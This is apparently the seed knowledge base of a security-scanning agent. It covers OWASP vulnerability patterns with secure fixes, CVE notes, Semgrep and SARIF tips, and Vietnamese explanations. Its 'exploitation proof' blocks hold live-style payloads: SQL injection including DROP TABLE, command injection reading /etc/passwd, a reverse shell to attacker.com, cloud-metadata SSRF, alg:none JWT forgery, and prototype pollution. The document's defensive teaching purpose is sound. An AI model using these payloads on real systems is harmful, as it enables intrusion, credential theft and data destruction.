# SECOND-KNOWLEDGE-BRAIN.md

**The Living Security Knowledge Base of vibe-security-guard-agent**
Auto-updated by `knowledge-updater` | Version-controlled | Append-only
Last Crawl: 2025-06-01 | Total Entries: 26 (Initial Seed)

> **Critical function**: This KB is the agent's security intelligence. It contains: (1) vulnerability patterns with concrete exploitation proofs, (2) secure coding patterns with rationale, (3) CVE intelligence for ecosystem libraries, (4) Vietnamese-language explanations for Vibe Coder education.

---

## Domain Keyword Index

**injection vulnerabilities**: [KB-V001], [KB-V002], [KB-V003]
**cryptographic failures**: [KB-V004], [KB-V005], [KB-V006]
**authentication & jwt**: [KB-V007], [KB-V008], [KB-V009]
**sensitive data exposure**: [KB-V010], [KB-V011]
**secure coding patterns**: [KB-S001]–[KB-S006]
**owasp**: [KB-V001]–[KB-V011]
**cve / library vulnerabilities**: [KB-C001]–[KB-C004]
**semgrep rules**: [KB-T001], [KB-T002]
**llm security analysis**: [KB-T003], [KB-T004]

---

## ═══ SECTION 1: VULNERABILITY PATTERNS (OWASP TOP 10) ═══

---

## [KB-V001] Vulnerability — SQL Injection (CWE-89, OWASP A03:2021)

**Severity**: CRITICAL
**Detection**: Semgrep (fast path)
**Domain**: [domain:injection]

### What It Is
SQL Injection occurs when user-supplied data is concatenated directly into a SQL query string, allowing an attacker to modify the query's structure and logic.

### Detection Pattern (TypeScript/JavaScript)
```typescript
// ❌ VULNERABLE — any of these patterns:
db.query("SELECT * FROM users WHERE email = '" + req.body.email + "'");
db.query(`SELECT * FROM users WHERE id = ${req.params.id}`);
db.execute("DELETE FROM orders WHERE id = " + orderId);
knex.raw("SELECT * FROM products WHERE name LIKE '%" + search + "%'");
```

### Exploitation Proof
```
POST /api/login
{ "email": "' OR '1'='1", "password": "anything" }

Query becomes: SELECT * FROM users WHERE email = '' OR '1'='1'
Result: Returns first user in table → attacker is logged in as that user.

POST /api/login  
{ "email": "'; DROP TABLE users; --", "password": "x" }

Query becomes: SELECT...; DROP TABLE users; --
Result: All users deleted.
```

### Secure Fix
```typescript
// ✅ SECURE — Parameterized queries:
// PostgreSQL (pg library)
db.query('SELECT * FROM users WHERE email = $1', [req.body.email]);

// MySQL (mysql2)
db.query('SELECT * FROM users WHERE email = ?', [req.body.email]);

// Prisma (uses parameterization internally)
prisma.user.findUnique({ where: { email: req.body.email } });

// TypeORM
userRepository.findOne({ where: { email: req.body.email } });
```

### Semgrep Rule Reference
`rules/semgrep/owasp-top10/injection.yml` → `sql-injection-template-literal`

### Giải thích tiếng Việt
> **Rủi ro**: Code đang ghép nối trực tiếp dữ liệu từ người dùng vào câu truy vấn SQL — kẻ tấn công có thể thay đổi cấu trúc câu lệnh SQL.
> **Kẻ tấn công có thể**: Đăng nhập không cần mật khẩu, đọc dữ liệu của tất cả người dùng, xóa toàn bộ database.
> **Cách sửa**: Dùng parameterized queries — dấu `?` hoặc `$1` được thư viện tự động escape, kẻ tấn công không thể thay đổi cấu trúc câu SQL.

### Citation
`OWASP. (2021). A03:2021 – Injection. owasp.org/Top10/A03_2021-Injection/`

---

## [KB-V002] Vulnerability — Command Injection (CWE-78, OWASP A03:2021)

**Severity**: CRITICAL
**Domain**: [domain:injection]

### Detection Pattern
```javascript
// ❌ VULNERABLE:
exec(`convert ${req.body.filename} output.jpg`);  // ImageMagick example
exec(`git clone ${req.body.repoUrl}`);
require('child_process').execSync(req.query.cmd);
```

### Exploitation Proof
```
GET /api/convert?filename=image.jpg;cat+/etc/passwd
exec: `convert image.jpg;cat /etc/passwd output.jpg`
Result: /etc/passwd contents returned to attacker.

// Reverse shell:
filename = "image.jpg; bash -i >& /dev/tcp/attacker.com/4444 0>&1"
```

### Secure Fix
```javascript
// ✅ Option 1: Use APIs instead of shell commands
const sharp = require('sharp');
await sharp(inputPath).toFile(outputPath);  // No shell, no injection

// ✅ Option 2: If shell is needed, use argument array (never string interpolation)
const { execFile } = require('child_process');
execFile('convert', [req.body.filename, 'output.jpg'], callback);  // Args as array

// ✅ Option 3: Validate filename strictly
if (!/^[a-zA-Z0-9._-]+$/.test(req.body.filename)) {
  throw new Error('Invalid filename');
}
```

---

## [KB-V003] Vulnerability — SSRF: Server-Side Request Forgery (CWE-918, OWASP A10:2021)

**Severity**: HIGH
**Domain**: [domain:injection]

### What It Is
When an application makes HTTP requests to a URL provided by a user, attackers can force the server to make requests to internal services.

### Detection Pattern
```javascript
// ❌ VULNERABLE:
const response = await fetch(req.body.url);
const data = await axios.get(req.query.webhook_url);
```

### Exploitation Proof
```
POST /api/preview-url
{ "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/" }
→ Returns AWS EC2 instance credentials (cloud metadata service)

{ "url": "http://localhost:8080/admin" }
→ Accesses internal admin panel not exposed to internet

{ "url": "file:///etc/passwd" }
→ Reads local files (if file:// scheme not blocked)
```

### Secure Fix
```javascript
// ✅ Allowlist approach (recommended):
const ALLOWED_DOMAINS = ['example.com', 'cdn.example.com'];

function validateUrl(url: string): void {
  const parsed = new URL(url);
  if (!ALLOWED_DOMAINS.includes(parsed.hostname)) {
    throw new Error('URL not in allowlist');
  }
  if (!['http:', 'https:'].includes(parsed.protocol)) {
    throw new Error('Only HTTP/HTTPS allowed');
  }
  // Block internal IPs
  if (isPrivateIP(parsed.hostname)) {
    throw new Error('Internal URLs not allowed');
  }
}
```

---

## [KB-V004] Vulnerability — Weak Password Hashing (CWE-327, OWASP A02:2021)

**Severity**: CRITICAL
**Domain**: [domain:cryptography]

### What It Is
Using hash functions designed for speed (MD5, SHA1, SHA256) to store passwords. These can be brute-forced with modern GPUs at billions of hashes per second.

### Detection Pattern
```javascript
// ❌ ALL VULNERABLE:
const hash = md5(password);              // MD5: cracked in milliseconds
const hash = sha1(password);             // SHA1: similar speed
const hash = sha256(password);           // SHA256: still too fast for passwords
const hash = crypto.createHash('md5').update(password).digest('hex');
```

### Exploitation Proof
```
Database leaked. Password hashes: ['5f4dcc3b5aa765d61d8327deb882cf99', ...]
MD5 hash → Google it → "5f4dcc3b..." is MD5 of "password"

With GPU: 
- MD5: ~10 billion attempts/second
- SHA256: ~4 billion attempts/second  
- bcrypt (cost=12): ~5 attempts/second → 2 billion times slower
```

### Secure Fix
```typescript
// ✅ SECURE — bcrypt (recommended):
import bcrypt from 'bcrypt';

// Storing password:
const SALT_ROUNDS = 12;  // Cost factor: higher = slower = more secure
const hash = await bcrypt.hash(password, SALT_ROUNDS);

// Verifying password:
const isValid = await bcrypt.compare(candidatePassword, storedHash);

// ✅ ALTERNATIVE — argon2 (even more secure, memory-hard):
import argon2 from 'argon2';
const hash = await argon2.hash(password);
const isValid = await argon2.verify(hash, candidatePassword);

// ✅ ALTERNATIVE — scrypt (built into Node.js crypto, no extra dep):
import { scrypt, randomBytes } from 'crypto';
const salt = randomBytes(32);
const hash = await promisify(scrypt)(password, salt, 64);
```

### Why bcrypt Cost Factor 12?
- Cost 10: ~65ms per hash (good for most apps)
- Cost 12: ~250ms per hash (recommended baseline)
- Cost 14: ~1s per hash (for highly sensitive apps)
- If attacker has 10B MD5/s and you use bcrypt-12: they get 40 attempts/s = 800 years to crack a random 12-char password

### Giải thích tiếng Việt
> **Rủi ro**: MD5/SHA1 có thể bị brute-force với tốc độ hàng tỷ lần thử mỗi giây. Nếu database bị lộ, mật khẩu của người dùng có thể bị crack trong vài giờ.
> **Cách sửa**: Dùng bcrypt với cost factor 12. bcrypt được thiết kế chậm có chủ đích — làm cho brute-force không khả thi về mặt kinh tế.

---

## [KB-V005] Vulnerability — Hardcoded Credentials/Secrets (CWE-798, OWASP A02:2021)

**Severity**: CRITICAL
**Domain**: [domain:secrets]

### Detection Patterns
```javascript
// ❌ ALL CRITICAL:
const jwtSecret = "mysupersecretkey123";
const apiKey = "sk-proj-abc123def456";
const dbPassword = "password123";
const awsKey = "AKIAIOSFODNN7EXAMPLE";

jwt.sign(payload, "hardcoded-secret-here");
new PrismaClient({ datasources: { db: { url: "postgresql://user:password@host/db" } } });
```

### Exploitation Proof
```
1. Attacker finds repo on GitHub (public or leaked)
2. Searches: "jwt.sign" → finds hardcoded secret
3. Now can forge any JWT token, authenticate as any user
4. Or: finds AWS key → charges $50,000 to your AWS account in minutes

Even "private" repos:
- Former employees have access
- Leaked via paste sites, git history
- CI/CD logs sometimes print env vars
```

### Secure Fix
```javascript
// ✅ Environment variables:
const jwtSecret = process.env.JWT_SECRET;
if (!jwtSecret || jwtSecret.length < 32) {
  throw new Error('JWT_SECRET must be at least 32 characters');
}

// ✅ Add to .gitignore:
// .env
// .env.local
// .env.*.local

// ✅ .env.example (commit this — no real values):
// JWT_SECRET=your-very-long-random-secret-here-at-least-32-chars
// DATABASE_URL=postgresql://user:password@localhost:5432/mydb
```

---

## [KB-V006] Vulnerability — Insecure Cryptographic Random (CWE-330, OWASP A02:2021)

**Severity**: HIGH
**Domain**: [domain:cryptography]

### What It Is
`Math.random()` is a pseudo-random number generator (PRNG) — it's designed for simulation and games, NOT security. Its output can be predicted.

### Detection Pattern
```javascript
// ❌ VULNERABLE for any security-sensitive use:
const token = Math.random().toString(36).substr(2);         // Password reset token
const sessionId = Math.random().toString();                  // Session ID
const otp = Math.floor(Math.random() * 1000000);            // OTP
const apiKey = Math.random().toString(36) + Math.random().toString(36);
```

### Exploitation Proof
```
Math.random() V8 engine uses xorshift128+.
Paper: "Hacking the JavaScript Lottery" (2016) — 
If attacker observes 2-3 Math.random() values (in public request IDs, etc.),
they can predict ALL future and past random values.
→ Password reset tokens become predictable.
```

### Secure Fix
```javascript
// ✅ Node.js crypto module (built-in, CSPRNG):
import { randomBytes, randomUUID } from 'crypto';

// Random token (hex, 256-bit entropy):
const token = randomBytes(32).toString('hex');

// UUID v4 (128-bit, standard format):
const sessionId = randomUUID();

// Random number in range (for OTPs etc.):
const otp = crypto.getRandomValues(new Uint32Array(1))[0] % 1000000;
```

---

## [KB-V007] Vulnerability — JWT Algorithm Confusion (CWE-287, OWASP A07:2021)

**Severity**: CRITICAL
**Domain**: [domain:authentication]

### What It Is
JWT supports multiple algorithms. The `alg: none` attack allows tokens with no signature. The RS256→HS256 attack allows using the PUBLIC key as the HMAC secret.

### Detection Patterns
```javascript
// ❌ VULNERABLE — alg:none bypass:
jwt.verify(token, secret, { algorithms: ['HS256', 'none'] });

// ❌ VULNERABLE — allowing RS256 and HS256 together:
jwt.verify(token, publicKey, { algorithms: ['RS256', 'HS256'] });
```

### Exploitation Proof
```
// Attacker creates token:
header: { "alg": "none" }
payload: { "userId": 1, "role": "admin" }
signature: ""  ← empty

// If server allows alg:none, this passes verification!
// Full admin access with zero cryptographic material.

// RS256→HS256 attack:
// Public key is... public. Attacker signs with public key using HMAC.
// Server verifies: jwt.verify(token, publicKey, { algorithms: ['RS256', 'HS256'] })
// HS256 path: HMAC(token, publicKey) === signature ← attacker can compute this!
```

### Secure Fix
```javascript
// ✅ Specify EXACTLY one algorithm. Never allow 'none'.
jwt.verify(token, process.env.JWT_SECRET, { algorithms: ['HS256'] });

// ✅ For RS256 (asymmetric):
jwt.verify(token, process.env.JWT_PUBLIC_KEY, { algorithms: ['RS256'] });
// NEVER allow both HS256 and RS256 in the same algorithms array.
```

---

## [KB-V008] Vulnerability — JWT Without Expiry (CWE-613, OWASP A07:2021)

**Severity**: MEDIUM
**Domain**: [domain:authentication]

### Detection Pattern
```javascript
// ❌ VULNERABLE — token never expires:
const token = jwt.sign({ userId: user.id }, process.env.JWT_SECRET);
// Missing: expiresIn option
```

### Risk
If a token is leaked (XSS, logs, man-in-middle on HTTP), attacker has permanent access. Cannot be invalidated without server-side token blacklist.

### Secure Fix
```javascript
// ✅ Short-lived access token + refresh token pattern:
const accessToken = jwt.sign(
  { userId: user.id, role: user.role },
  process.env.JWT_SECRET,
  { expiresIn: '15m' }  // Short-lived: 15 minutes
);

const refreshToken = jwt.sign(
  { userId: user.id },
  process.env.JWT_REFRESH_SECRET,
  { expiresIn: '7d' }  // Longer-lived refresh token
);
// Store refreshToken hash in DB (for revocation capability)
```

---

## [KB-V009] Vulnerability — Missing Authentication on Sensitive Endpoints (CWE-306, OWASP A01:2021)

**Severity**: CRITICAL (on sensitive data) / HIGH (on other endpoints)
**Domain**: [domain:authentication]

### AI-Generated Code Pattern
AI generators often create CRUD routes without authentication middleware, especially in "quick setup" mode:

```javascript
// ❌ VULNERABLE — common AI-generated pattern:
app.get('/api/users', async (req, res) => {
  const users = await prisma.user.findMany();
  res.json(users);
});

app.delete('/api/users/:id', async (req, res) => {
  await prisma.user.delete({ where: { id: req.params.id } });
  res.json({ success: true });
});
// No auth middleware — anyone can list or delete all users!
```

### Secure Fix
```javascript
// ✅ Auth middleware applied to sensitive routes:
router.get('/api/users', authenticate, authorize('ADMIN'), async (req, res) => {
  const users = await prisma.user.findMany();
  res.json(users);
});

// ✅ Or apply to entire router:
const adminRouter = express.Router();
adminRouter.use(authenticate, authorize('ADMIN'));
adminRouter.get('/users', async (req, res) => { ... });
adminRouter.delete('/users/:id', async (req, res) => { ... });
```

---

## [KB-V010] Vulnerability — Stack Trace / Error Object Exposed to Client (CWE-209, OWASP A05:2021)

**Severity**: MEDIUM
**Domain**: [domain:information-disclosure]

### Detection Pattern
```javascript
// ❌ VULNERABLE — common AI-generated error handling:
app.use((err, req, res, next) => {
  res.status(500).json({ error: err });          // Raw Error object
  res.status(500).json({ error: err.stack });    // Stack trace
  res.status(500).json({ error: err.message });  // May reveal internals
});
```

### What This Reveals
Stack traces reveal: file paths, line numbers, framework versions, library names, database query structure, internal variable names — all useful for reconnaissance before an attack.

### Secure Fix
```javascript
// ✅ Generic error to client, detailed error to logs:
app.use((err, req, res, next) => {
  const correlationId = crypto.randomUUID();
  
  // Log FULL details server-side with correlation ID for debugging
  logger.error({
    correlationId,
    error: err.message,
    stack: err.stack,
    path: req.path,
    method: req.method,
  });
  
  // Return ONLY generic message to client
  res.status(500).json({
    error: 'Internal server error',
    correlationId,  // User can share this with support
  });
});
```

---

## [KB-V011] Vulnerability — Sensitive Data in Logs (CWE-532, OWASP A09:2021)

**Severity**: MEDIUM
**Domain**: [domain:information-disclosure]

### Detection Pattern
```javascript
// ❌ VULNERABLE:
console.log('User login attempt:', { email, password });
console.log('JWT generated:', token);
console.log('Payment processed:', { cardNumber, cvv });
logger.info('Auth:', { user, password: user.password });
```

### Risk
Logs are often:
- Stored in less secure locations than databases
- Accessible to more people (ops, DevOps, log aggregation services)
- Retained longer than necessary
- Not encrypted at rest

### Secure Fix
```javascript
// ✅ Log WHAT happened, not sensitive VALUES:
console.log('Login attempt:', { email: maskEmail(email), success: true });
console.log('JWT generated for userId:', user.id);  // ID, not the token
console.log('Payment processed:', { last4: cardNumber.slice(-4), amount });

function maskEmail(email: string): string {
  const [local, domain] = email.split('@');
  return `${local[0]}***@${domain}`;
}
```

---

## ═══ SECTION 2: SECURE CODING PATTERNS ═══

---

## [KB-S001] Secure Pattern — Parameterized Queries

**Category**: SQL Injection Prevention
**Applies to**: All database interaction code

The parameterized query pattern separates code from data — the query structure is fixed, and user input is passed as a separate parameter that the database driver handles safely.

```typescript
// The canonical secure database query pattern:
// PostgreSQL (pg)
const result = await client.query(
  'SELECT * FROM users WHERE email = $1 AND status = $2',
  [userEmail, 'active']
);

// MySQL (mysql2 with prepared statements)
const [rows] = await connection.execute(
  'SELECT * FROM orders WHERE user_id = ? AND status = ?',
  [userId, 'pending']
);

// Prisma (parameterized by default)
const user = await prisma.user.findUnique({
  where: { email: userEmail }
});

// TypeORM (using QueryBuilder — safe)
const users = await userRepository
  .createQueryBuilder('user')
  .where('user.email = :email', { email: userEmail })
  .getMany();
```

---

## [KB-S002] Secure Pattern — Defense in Depth for Authentication

**Category**: Authentication

```typescript
// Complete secure authentication implementation:

// 1. Password hashing with bcrypt
const BCRYPT_ROUNDS = 12;
const passwordHash = await bcrypt.hash(password, BCRYPT_ROUNDS);

// 2. Timing-safe comparison (prevents timing attacks)
const isValid = await bcrypt.compare(candidatePassword, storedHash);
// bcrypt.compare is already timing-safe

// 3. JWT with short expiry + correct algorithm
const accessToken = jwt.sign(
  { sub: userId, role: userRole },
  process.env.JWT_SECRET!,
  { 
    algorithm: 'HS256',
    expiresIn: '15m',
    issuer: 'your-app-name',
  }
);

// 4. JWT verification with explicit algorithm
const payload = jwt.verify(
  token, 
  process.env.JWT_SECRET!,
  { algorithms: ['HS256'] }  // NEVER include 'none'
) as JWTPayload;

// 5. Rate limiting on auth endpoints
import rateLimit from 'express-rate-limit';
const authLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,  // 15 minutes
  max: 10,                     // Max 10 attempts
  message: 'Too many login attempts',
});
app.post('/login', authLimiter, loginHandler);
```

---

## [KB-S003] Secure Pattern — Error Handling Without Information Disclosure

```typescript
// The correct error handling pattern:

// Global error handler (Express):
app.use((err: Error, req: Request, res: Response, next: NextFunction) => {
  const correlationId = crypto.randomUUID();
  
  // Categorize error type
  if (err instanceof ValidationError) {
    // Validation errors ARE safe to return (user-caused, no internal info)
    return res.status(400).json({ 
      error: err.message,
      fields: err.fields  // Specific field errors are OK
    });
  }
  
  if (err instanceof AuthError) {
    // Auth errors: minimal info (don't reveal whether user exists)
    return res.status(401).json({ error: 'Authentication required' });
  }
  
  // All other errors: log internally, return generic message
  logger.error({ correlationId, error: err.message, stack: err.stack });
  return res.status(500).json({ 
    error: 'An unexpected error occurred',
    correlationId  // Safe to return — helps support without revealing internals
  });
});
```

---

## [KB-S004] Secure Pattern — Environment Variable Management

```javascript
// ✅ Correct env var usage with validation:
import { z } from 'zod';

const envSchema = z.object({
  JWT_SECRET: z.string().min(32, 'JWT_SECRET must be at least 32 characters'),
  DATABASE_URL: z.string().url(),
  NODE_ENV: z.enum(['development', 'test', 'production']),
  PORT: z.coerce.number().default(3000),
});

// Validate at startup — fail fast if misconfigured
const env = envSchema.parse(process.env);

export default env;

// ✅ How to generate a strong secret:
// node -e "console.log(require('crypto').randomBytes(32).toString('hex'))"
// Output: a9f2c4e8b1d3f6a8c2e4b7d9f1a3c5e7b9d1f3a5c7e9b1d3f5a7c9e1b3d5f7a9
```

---

## [KB-S005] Secure Pattern — Output Encoding for XSS Prevention

```typescript
// ✅ Use templating engines that auto-escape:
// React: JSX auto-escapes by default
const Component = ({ userContent }) => <div>{userContent}</div>;  // Safe

// ❌ Dangerous React patterns:
<div dangerouslySetInnerHTML={{ __html: userContent }} />  // XSS if userContent is untrustworthy

// ✅ For server-side HTML (EJS, Handlebars):
// EJS: <%= variable %> auto-escapes, <%- variable %> is raw (dangerous)
// Handlebars: {{ variable }} auto-escapes, {{{ variable }}} is raw (dangerous)

// ✅ If you must sanitize HTML (rich text editors etc.):
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(userHtml, { ALLOWED_TAGS: ['p', 'b', 'i'] });
```

---

## [KB-S006] Secure Pattern — Secure File Upload

```typescript
// ✅ Complete secure file upload:
import multer from 'multer';
import path from 'path';
import { v4 as uuidv4 } from 'uuid';

// 1. Validate file type by MIME type AND extension
const ALLOWED_TYPES = ['image/jpeg', 'image/png', 'image/webp'];
const ALLOWED_EXTENSIONS = ['.jpg', '.jpeg', '.png', '.webp'];

// 2. Generate random filename (never use user-provided filename)
const storage = multer.diskStorage({
  destination: './uploads/',
  filename: (req, file, cb) => {
    const ext = path.extname(file.originalname).toLowerCase();
    if (!ALLOWED_EXTENSIONS.includes(ext)) {
      return cb(new Error('Invalid file type'));
    }
    // Random UUID filename — prevents path traversal
    cb(null, `${uuidv4()}${ext}`);
  }
});

// 3. Limit file size
const upload = multer({
  storage,
  limits: { fileSize: 5 * 1024 * 1024 },  // 5MB max
  fileFilter: (req, file, cb) => {
    if (ALLOWED_TYPES.includes(file.mimetype)) {
      cb(null, true);
    } else {
      cb(new Error('Only JPEG, PNG, WebP images allowed'));
    }
  }
});
```

---

## ═══ SECTION 3: CVE INTELLIGENCE ═══

---

## [KB-C001] CVE — jsonwebtoken Library Vulnerabilities

**Affected**: `jsonwebtoken` < 9.0.0
**Severity**: CRITICAL
**CVE**: CVE-2022-23529 (9.0), CVE-2022-23540 (PKCS1 padding), CVE-2022-23541

### Key Vulnerability
`jsonwebtoken` < 9.0.0: Improper handling of asymmetric key confusion allows algorithm confusion attacks.

### Detection
```javascript
// Check package.json:
"jsonwebtoken": "^8.*"  // ← VULNERABLE
"jsonwebtoken": "^9.*"  // ← Fixed
```

### Fix
```bash
npm install jsonwebtoken@latest  # Install 9.0+
```

### Additional Secure Usage for v9+
```javascript
// Always specify algorithm explicitly (even in v9):
jwt.verify(token, secret, { algorithms: ['HS256'] });
```

---

## [KB-C002] CVE — Node.js `path.join()` Traversal on Windows

**Affects**: Node.js on Windows, path handling code
**Severity**: HIGH
**Behavior**: `path.join('/uploads', req.params.filename)` on Windows may not prevent `..` traversal

### Detection Pattern
```javascript
// Potentially vulnerable on Windows:
const filePath = path.join('/uploads', req.params.filename);
fs.readFile(filePath, ...);
```

### Secure Fix
```javascript
// ✅ Always resolve and verify the path stays within allowed directory:
const uploadsDir = path.resolve('./uploads');
const requestedFile = path.resolve(uploadsDir, req.params.filename);

// Verify the resolved path starts with the uploads directory
if (!requestedFile.startsWith(uploadsDir + path.sep)) {
  throw new Error('Path traversal detected');
}

fs.readFile(requestedFile, ...);
```

---

## [KB-C003] CVE — Prototype Pollution in Lodash (CVE-2019-10744)

**Affects**: `lodash` < 4.17.12
**Severity**: CRITICAL (in some contexts)

### What It Is
`_.merge()`, `_.mergeWith()`, `_.set()`, and related methods in old Lodash can pollute the Object prototype when given attacker-controlled keys like `__proto__`.

### Detection
```javascript
// Potentially exploitable:
_.merge({}, JSON.parse(req.body));  // If body contains {"__proto__": {"admin": true}}
```

### Fix
```bash
npm install lodash@latest  # 4.17.21+ is patched
```

---

## [KB-C004] CVE — Express.js Path Traversal (Various)

**Category**: Express security best practices
**Source**: Express.js security docs

### Express Security Checklist
```javascript
// 1. Use helmet for security headers
import helmet from 'helmet';
app.use(helmet());

// 2. Rate limiting
import rateLimit from 'express-rate-limit';
app.use(rateLimit({ windowMs: 15 * 60 * 1000, max: 100 }));

// 3. Body size limits
app.use(express.json({ limit: '10kb' }));

// 4. Disable x-powered-by
app.disable('x-powered-by');  // Or helmet does this

// 5. Production error handling
if (app.get('env') === 'production') {
  app.use((err, req, res, next) => {
    res.status(500).json({ error: 'Internal server error' });
  });
}
```

---

## ═══ SECTION 4: TECHNICAL RESEARCH ═══

---

## [KB-T001] Technical — Semgrep Rule Writing Best Practices

**Source**: Semgrep documentation + community
**Relevance Score**: 1.0
**Categories**: rule-library

### Pattern Matching Tips

```yaml
# Use pattern-not to reduce false positives:
rules:
  - id: example-with-exception
    pattern: db.query($QUERY + $USER_INPUT)
    pattern-not: db.query($QUERY + sanitize($USER_INPUT))  # exclude sanitized
    
# Use metavariable-regex for string matching:
    metavariable-regex:
      metavariable: $ENV_VAR
      regex: ".*(SECRET|KEY|PASSWORD|TOKEN|API).*"
      
# Use pattern-inside to scope to specific contexts:
    pattern-inside: |
      app.get($ROUTE, async ($REQ, $RES) => {
        ...
      })
```

### Testing Rules
```bash
# Test a specific rule file:
semgrep --config ./rules/semgrep/crypto-misuse.yml ./tests/fixtures/

# Test for false positives:
semgrep --config ./rules/semgrep/crypto-misuse.yml ./tests/fixtures/clean-samples/
# Expected output: 0 findings

# Performance test:
time semgrep --config auto ./large-project/
```

---

## [KB-T002] Technical — SARIF Format for GitHub Security Tab

**Source**: OASIS SARIF standard + GitHub docs
**Relevance Score**: 0.95
**Categories**: reporting

```typescript
// Minimal SARIF 2.1.0 output for GitHub Security:
const sarif = {
  version: "2.1.0",
  $schema: "https://raw.githubusercontent.com/oasis-tcs/sarif-spec/master/Schemata/sarif-schema-2.1.0.json",
  runs: [{
    tool: {
      driver: {
        name: "vibe-security-guard",
        version: "1.0.0",
        rules: findings.map(f => ({
          id: f.rule_id,
          shortDescription: { text: f.message },
          properties: { tags: [f.category, f.cwe_id] }
        }))
      }
    },
    results: findings.map(f => ({
      ruleId: f.rule_id,
      level: severityToSarifLevel(f.severity),  // "error" | "warning" | "note"
      message: { text: f.message },
      locations: [{
        physicalLocation: {
          artifactLocation: { uri: f.file },
          region: { startLine: f.line_start, endLine: f.line_end }
        }
      }]
    }))
  }]
};
```

---

## [KB-T003] Technical — LLM Security Analysis False Positive Reduction

**Source**: AppSec research + practical experience
**Relevance Score**: 0.95
**Categories**: llm-analyzer

### Why LLM Verification Is Critical

Semgrep pattern matching has known false positive patterns:
1. **Sanitized input**: Code sanitizes input before the flagged operation, but Semgrep can't follow data flow
2. **Trusted internal calls**: The flagged function is only called with developer-controlled constants
3. **Test code**: The vulnerability exists in test fixtures (intentionally), not production code

### LLM Verification Prompt Pattern

```
For false positive reduction, the verification prompt must ask:
1. "Can an external attacker control the flagged input?"
2. "Is there sanitization between input and the flagged operation?"
3. "What is the actual attack chain from user HTTP request to this line?"

If the LLM cannot construct a concrete attack chain → mark as LOW confidence or false positive.
```

### Cost Optimization

```typescript
// Only escalate to LLM for CRITICAL/HIGH findings in security-critical files:
const HIGH_RISK_FILE_PATTERNS = [
  /auth/, /login/, /password/, /token/, /jwt/,
  /api\//, /routes\//, /controllers\//,
  /database/, /db/, /query/, /repository/,
];

function shouldEscalateToLLM(finding: SemgrepFinding): boolean {
  return (
    finding.severity === 'ERROR' &&  // CRITICAL/HIGH in our mapping
    HIGH_RISK_FILE_PATTERNS.some(p => p.test(finding.file))
  );
}
```

---

## 📅 Update Log

| Date | Entries Added | Sources | Triggered By |
|------|--------------|---------|-------------|
| 2025-06-01 | 26 (initial seed) | OWASP Top 10, CVE database, Semgrep docs, AppSec research | Project initialization |

---

## 🔍 Upcoming Crawl Targets

- [ ] OWASP Top 10 2025 update (if released)
- [ ] npm security advisories — Node.js ecosystem CVEs
- [ ] NVD (nvd.nist.gov) — new CVEs for: express, jsonwebtoken, bcrypt, mongoose, prisma, sequelize
- [ ] GitHub Security Advisory Database — JS/Python ecosystem
- [ ] Semgrep rule registry — new community rules

---

*Append-only. Tagged: [vuln:injection], [vuln:crypto], [vuln:auth], [vuln:secrets], [vuln:disclosure], [pattern:secure-coding], [cve:npm], [tool:semgrep], [tool:llm-analysis]*
